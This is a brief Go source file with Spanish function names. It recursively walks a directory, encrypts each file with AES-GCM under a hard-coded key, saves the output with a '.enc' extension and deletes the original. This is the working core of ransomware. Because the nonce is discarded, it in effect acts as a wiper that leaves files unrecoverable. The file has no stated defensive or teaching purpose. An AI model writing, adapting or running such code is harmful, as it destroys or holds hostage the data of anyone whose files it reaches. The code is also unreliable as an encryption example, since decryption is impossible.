package main

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"encoding/hex"
	"io/fs"
	"os"
	"path/filepath"
)

// ENCRIPTACIÓN
func encriptarArchivo(path string) error {
	archivo, err := os.ReadFile(path)
	if err != nil {
		return err
	}

	key, _ := hex.DecodeString("6368616e676520746869732070617373776f726420746f206120736563726574")

	block, err := aes.NewCipher(key)
	if err != nil {
		return err
	}

	aesgcm, err := cipher.NewGCM(block)
	if err != nil {
		return err
	}

	nonce := make([]byte, aesgcm.NonceSize())
	if _, err := rand.Read(nonce); err != nil {
		panic(err.Error())
	}

	contenido := aesgcm.Seal(nil, nonce, archivo, nil)

	err = guardarArchivoCifrado(path, contenido)
	if err != nil {
		return err
	}

	return os.Remove(path)
}

func guardarArchivoCifrado(path string, contenido []byte) error {
	err := os.WriteFile(path+".enc", contenido, 0644)
	if err != nil {
		return err
	}

	return nil
}

func encriptarDirectorio(path string) error {
	return filepath.WalkDir(path, func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}

		if d.IsDir() {
			return nil
		}

		return encriptarArchivo(path)
	})
}
